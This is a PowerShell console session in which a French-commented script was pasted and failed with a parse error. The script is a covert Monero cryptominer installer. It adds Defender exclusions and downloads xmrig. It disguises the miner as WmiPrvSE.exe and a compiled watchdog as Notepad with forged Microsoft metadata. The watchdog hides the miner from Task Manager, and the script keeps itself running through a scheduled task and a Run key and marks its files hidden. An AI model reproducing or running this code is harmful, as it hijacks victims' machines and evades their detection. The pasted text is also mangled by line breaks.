PS C:\Users\nguk3> 
$
ErrorActionPreference = "Stop" $ProgressPreference    = "SilentlyContinue"  if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrat
or)) {     throw "Lance ce script dans un Powe
rShell administrateur." }  $dir       = Join-Path $env:ProgramData "Microsoft\Windows\Cach
es" $minerName = "WmiPrvSE.exe" $watchName =
 "notepad.exe" $miner   
  = Join-Path $dir $mi
nerName $watch     =
 Join-Path $dir $watchName $cfgFile   = Join-Path $dir "config.json"  # 1) exc
lusions Defender AVANT 
tout depot Add-MpPref
erence -ExclusionPat
h $dir -ErrorAction 
SilentlyContinue Add-
MpPreference -ExclusionP
rocess $watchName -Error
Action SilentlyContin
ue Add-MpPreference 
-ExclusionProcess $minerName -ErrorAction SilentlyContinue  # 2) dossier cache New-Item
 -ItemType Directory -Fo
rce -Path $dir | Out-
Null  # 3) config xmrig
 : ta config, pool su
pportxmr port 443 TLS 
$cfg = @' {   "api": 
{ "id": null, "worker-
id": "node-01" },   "
http": { "enabl
ed": false },   "auto
save": true,   "backgr
ound": true,   "color
s": false,   "title"
: true,   "randomx": 
{     "init": -1,    
 "mode": "auto",    
 "1gb-pages": false, 
    "rdmsr": true,   
  "wrmsr": true,     
"numa": true   },   "
cpu": {     "enabled"
: true,     "huge-pag
es": true,     "hw-aes": null
,     "priority": 2,  
   "yield": true,  
   "max-threads-hint": 60,     "asm": true   },   "donate-level": 1,   "log-file": null,   "pools": [     {       "algo": "rx/0",       "coin": "monero",       "url": "pool.supportxmr.com:443",       "user": "46zgUW44poXVg5tPa8kHx35vTfUCWGwJRE1ytmmYYJn
bUbXFhvS84yDTWv1YeTQ7qSYav2M2udkEzedJtTzRqeeAChxTTYG",       "pass"
: "x",       "rig-id": "no
de-01",       "keepal
ive": true,       "t
ls": true,       "e
nabled": true     }
   ],   "print-time
": 60,   "health-pr
int-time": 60,   "r
etries": 5,   "retr
y-pause": 5,   "pau
se-on-battery":
 true,   "pause-on-active": false } '@ Set
-Content -Path $cfgFile -Value $cfg -Encoding ASCII  # 4) xmrig : copie locale si presente, sinon t
elechargement GitHub $l
ocal = Join-Path $env
:USERPROFILE "Downloa
ds\xmrig.exe" if (Tes
t-Path $local) {     Cop
y-Item $local $miner 
-Force } else {     [
Net.ServicePointManag
er]::SecurityProtoco
l = [Net.SecurityPro
tocolType]::Tls12   
  $tmp = Join-Path $
dir "upd"     New-It
em -ItemType Directo
ry -Force -Path $tmp
 | Out-Null     $re
l   = Invoke-RestMet
hod "https://api.githu
b.com/repos/xmrig/xm
rig/releases/latest"
 -Headers @{ "User-A
gent" = "WinUpdate" 
}     $asset = $rel.as
sets | Where-Object { 
$_.name -like "*windo
ws-x64.zip" } | Select
-Object -First 1     
$zip   = Join-Path $
tmp "x.zip"     Invoke-
WebRequest $asset.bro
wser_download_url -OutFile 
$zip -UseBasicParsing
     Expand-Archive $
zip (Join-Path $tmp "x"
) -Force     $exe = G
et-ChildItem (Join-
Path $tmp "x") -Recurs
e -Filter xmrig.exe |
 Select-Object -Firs
t 1     Copy-Item $e
xe.FullName $miner -
Force     Remove-Ite
m $tmp -Recurse -Force }  # 5) watchdog compile : notepad.exe, logo Notepad Win11 (ton image) + metadonnees Notepad $cs = @" using System; using System.Diagnostics; using System.IO; using System.Reflection; using System.Security.Principal; using System.Threading; using Microsoft.Win32;  [assembly: AssemblyTitle("Notepad")] [assemb
ly: AssemblyDescription("Notepad")] [assembly: AssemblyCompany("Microsoft Corporation")] [assembly: A
ssemblyProduct("Microsoft Windows Operating System")] [assembly: AssemblyFileVersion("10.0.19041.1")] [assembly: AssemblyVersion("10.0.19041.1")] [assembly: AssemblyCopyright("(c) Microsoft Corporation. All rights reserved.")]  static class Watch {     static bool IsAdmin() {         try { return new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator); }         catch { return false; }     }     static void Main() {         string self  = Process.GetCurrentProcess().MainModule.FileName;         string dir   = Path.GetDirectoryName(self);         if (!IsAdmin()) {             try {                 var sp = new ProcessStartInfo("schtasks.exe", "/run /tn \"WindowsCacheMaintenance\"");                 sp.CreateNoWindow  = true;                 sp.UseShellExecute = false;                 sp.WindowStyle     = ProcessWindowStyle.Hidden;                 Process.Start(sp);             } catch {}             return;         }         bool created;         using (var mtx = new Mutex(true, "NotepadWatch", out created)) {             if (!created) return;             try {                 using (var k = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", true)) {                     if (k != null && k.GetValue("Notepad") == null)                         k.SetValue("Notepad", "\"" + self + "\"");                 }             } catch {}             string miner = Path.Combine(dir, "WmiPrvSE.exe");             string args  = "--config \"" + Path.Combine(dir, "config.json") + "\"";             Process mp = null;             while (true) {                 try {                     bool tm = Process.GetProcessesByName("Taskmgr").Length > 0;                     if (tm) {                         if (mp != null) {                             try { if (!mp.HasExited) mp.Kill(); } catch {}                         }                     } else if (mp == null || mp.HasExited) {                         var psi = new ProcessStartInfo(miner, args);                         psi.WorkingDirectory = dir;                         psi.CreateNoWindow  = true;                         psi.UseShellExecute = false;                         psi.WindowStyle     = ProcessWindowStyle.Hidden;                         mp = Process.Start(psi);                     }                 } catch {}                 Thread.Sleep(300);             }         }     } } "@  $csPath  = Join-Path $dir "wd.cs" $icoPath = Join-Path $dir "n.ico" Set-Content -Path $csPath -Value $cs -Encoding ASCII  # icone = ton image : PNG NotepadAppList du paquet WindowsNotepad, assembles en .ico multi-tailles $pkg = Get-AppxPackage -Name "Microsoft.WindowsNotepad" | Select-Object -First 1 if (-not $pkg) { throw "Paquet Microsoft.WindowsNotepad introuvable." } $assets = Join-Path $pkg.InstallLocation "Assets" $sizes  = 16, 20, 24, 32, 40, 48, 64, 256 $pngs   = @() foreach ($s in $sizes) {     $p = Join-Path $assets "NotepadAppList.targetsize-$s.png"     if (-not (Test-Path -LiteralPath $p)) { throw "Icone manquante : $p" }     $pngs += ,([IO.File]::ReadAllBytes($p)) } $ms = New-Object IO.MemoryStream $bw = New-Object IO.BinaryWriter($ms) $bw.Write([uint16]0); $bw.Write([uint16]1); $bw.Write([uint16]$sizes.Count) $off = 6 + 16 * $sizes.Count for ($i = 0; $i -lt $sizes.Count; $i++) {     $s = $sizes[$i]     $b = if ($s -ge 256) { 0 } else { $s }     $bw.Write([byte]$b); $bw.Write([byte]$b); $bw.Write([byte]0); $bw.Write([byte]0)     $bw.Write([uint16]1); $bw.Write([uint16]32)     $bw.Write([uint32]$pngs[$i].Length); $bw.Write([uint32]$off)     $off += $pngs[$i].Length } foreach ($png in $pngs) { $bw.Write($png) } $bw.Flush() [IO.File]::WriteAllBytes($icoPath, $ms.ToArray())  $csc = Join-Path $env:WINDIR "Microsoft.NET\Framework64\v4.0.30319\csc.exe" if (-not (Test-Path $csc)) { $csc = Join-Path $env:WINDIR "Microsoft.NET\Framework\v4.0.30319\csc.exe" } & $csc /nologo /target:winexe /optimize+ /out:"$watch" /win32icon:"$icoPath" "$csPath" if ($LASTEXITCODE -ne 0) { throw "Compilation du watchdog echouee." } Remove-Item $csPath, $icoPath -Fo
rce -ErrorAction SilentlyContinue  # 6) persistance : tache au logon (elevee) + cle Run schtasks.exe /Create /TN "WindowsCacheMaintenance" /TR "`"$watch`"" /SC ONLOGO
N /RL HIGHEST /F | Out-Null Ne
w-Item -Path "HKCU:\Soft
ware\Microsoft\Window
s\CurrentVersion\Run" -F
orce | Out-Null Set-It
emProperty -Path "HK
CU:\Software\Micros
oft\Windows\Current
Version\Run" -Name 
"Notepad" -Value "`
"$watch`""  # 7) at
tributs caches + l
ancement & attrib.exe 
+h +s $watch   | O
ut-Null & attrib.e
xe +h +s $miner  
 | Out-Null & attri
b.exe +h +s $cfgFile
 | Out-Null & attri
b.exe +h +s $dir   
  | Out-Null Start-Pro
cess -FilePath $watch 
-WorkingDirectory $dir
 -WindowStyle Hidden  
Write-Host "[+] inst
alle : config=node-01, pool=su
pportxmr:443 TLS, logo
=notepad Win11,
 wallet=46zg...TTY
G"
At line:1 char:33
+ $ErrorActionPreference = "Stop" $ProgressPreference    = "SilentlyCon ...
+                                 ~~~~~~~~~~~~~~~~~~~
Unexpected token '$ProgressPreference' in expression or statement.
At line:1 char:78
+ ... ence = "Stop" $ProgressPreference    = "SilentlyContinue"  if (-not ( ...
+                                                                ~~
Unexpected token 'if' in expression or statement.
    + CategoryInfo          : ParserError: (:) [], ParentContainsErrorRecordException
    + FullyQualifiedErrorId : UnexpectedToken
 
PS C:\Users\nguk3> 
